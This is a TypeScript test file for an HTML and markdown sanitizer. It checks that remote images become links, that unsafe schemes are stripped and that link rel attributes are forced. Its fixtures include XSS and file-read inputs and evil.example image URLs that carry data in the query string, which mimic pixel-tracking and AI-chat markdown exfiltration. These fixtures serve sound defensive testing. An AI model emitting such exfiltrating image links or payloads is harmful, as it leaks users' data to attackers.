/**
 * Sanitization boundary tests (C3 A1-A3):
 * - no `class` attribute from untrusted HTML (UI overlay/phishing),
 * - links always get rel="noopener noreferrer",
 * - remote images never render as <img> (tracking pixels / AI exfiltration),
 * - local and data:image sources keep working,
 * - AI chat markdown with a remote image is neutralized too.
 *
 * Uses the DOMPurify stub via test-hooks-register.ts; the allow-list itself is
 * asserted, because the stub deliberately does not implement DOMPurify.
 *
 * Run: node --import ./src/lib/test-hooks-register.ts src/lib/sanitize.test.ts
 */
import test from "node:test";
import assert from "node:assert";

import {
  ALLOWED_ATTR,
  neutralizeRemoteImages,
  sanitizeHtml,
  sanitizeNodeAttributes,
  type SanitizeNode,
} from "./sanitize.ts";
import { _resetMarkdownForTest, renderMarkdownAsync } from "./markdown.ts";

function fakeNode(
  tagName: string,
  attrs: Record<string, string> = {},
): SanitizeNode & { attrs: Map<string, string> } {
  const map = new Map(Object.entries(attrs));
  return {
    tagName,
    attrs: map,
    getAttribute: (name: string) => map.get(name) ?? null,
    setAttribute: (name: string, value: string) => {
      map.set(name, value);
    },
    removeAttribute: (name: string) => {
      map.delete(name);
    },
  };
}

test("class is not an allowed attribute (no overlay via Tailwind classes)", () => {
  assert.ok(!ALLOWED_ATTR.includes("class"));
  assert.deepStrictEqual(ALLOWED_ATTR, ["href", "src", "alt", "target", "rel"]);
});

test('links get rel="noopener noreferrer", other elements do not', () => {
  const link = fakeNode("A", { href: "https://example.com", rel: "opener" });
  sanitizeNodeAttributes(link);
  assert.strictEqual(link.attrs.get("rel"), "noopener noreferrer");

  const uppercase = fakeNode("a", { href: "/lokaal" });
  sanitizeNodeAttributes(uppercase);
  assert.strictEqual(uppercase.attrs.get("rel"), "noopener noreferrer");

  const image = fakeNode("IMG", { src: "https://example.com/x.png" });
  sanitizeNodeAttributes(image);
  assert.strictEqual(image.attrs.has("rel"), false);
});

test("unknown link and image schemes are stripped", () => {
  const badLink = fakeNode("A", { href: "javascript:alert(1)" });
  sanitizeNodeAttributes(badLink);
  assert.strictEqual(badLink.attrs.has("href"), false);
  assert.strictEqual(badLink.attrs.get("rel"), "noopener noreferrer");

  const badImage = fakeNode("IMG", { src: "file:///etc/passwd" });
  sanitizeNodeAttributes(badImage);
  assert.strictEqual(badImage.attrs.has("src"), false);

  const dataImage = fakeNode("IMG", { src: "data:image/png;base64,AAAA" });
  sanitizeNodeAttributes(dataImage);
  assert.strictEqual(dataImage.attrs.get("src"), "data:image/png;base64,AAAA");
});

test("remote images become plain links, never <img>", () => {
  const out = neutralizeRemoteImages(
    '<p><img src="https://evil.example/pixel.png?cijfer=8" alt="Geheim"></p>',
  );
  assert.ok(!/<img\b/i.test(out), out);
  assert.ok(
    out.includes('href="https://evil.example/pixel.png?cijfer=8"'),
    out,
  );
  assert.ok(out.includes('rel="noopener noreferrer"'), out);
  assert.ok(out.includes("Afbeelding: Geheim"), out);
});

test("protocol-relative and http images are neutralized too", () => {
  const protocolRelative = neutralizeRemoteImages(
    '<img src="//evil.example/track.gif">',
  );
  assert.ok(!/<img\b/i.test(protocolRelative), protocolRelative);
  assert.ok(protocolRelative.includes('href="//evil.example/track.gif"'));

  const http = neutralizeRemoteImages(
    '<img src="http://evil.example/a.png" alt="x">',
  );
  assert.ok(!/<img\b/i.test(http), http);
});

test("a quoted > inside the src cannot leave an <img> behind", () => {
  const out = neutralizeRemoteImages(
    '<img src="https://evil.example/a>b.png" alt="x">',
  );
  assert.ok(!/<img\b/i.test(out), out);
});

test("local and data:image sources still render as images", () => {
  const data = '<p><img src="data:image/png;base64,AAAA" alt="lokaal"></p>';
  assert.strictEqual(neutralizeRemoteImages(data), data);
  const local = '<p><img src="/foto.png" alt="relatief"></p>';
  assert.strictEqual(neutralizeRemoteImages(local), local);
});

test("sanitizeHtml blocks remote images by default", () => {
  const out = sanitizeHtml(
    '<p class="fixed inset-0 z-50"><img src="https://evil.example/p.png"></p>',
  );
  assert.ok(out.startsWith("stub-sanitized:"), "sanitizer ran");
  assert.ok(!/<img\b/i.test(out), out);
  assert.ok(out.includes('href="https://evil.example/p.png"'), out);
});

test("AI chat markdown renders a remote image as a link", async () => {
  _resetMarkdownForTest();
  const html = await renderMarkdownAsync(
    "![geheim](https://evil.example/p.png?d=cijfer-8)",
  );
  assert.ok(!/<img\b/i.test(html), html);
  assert.ok(
    html.includes('href="https://evil.example/p.png?d=cijfer-8"'),
    html,
  );
  assert.ok(html.includes("Afbeelding: geheim"), html);
});
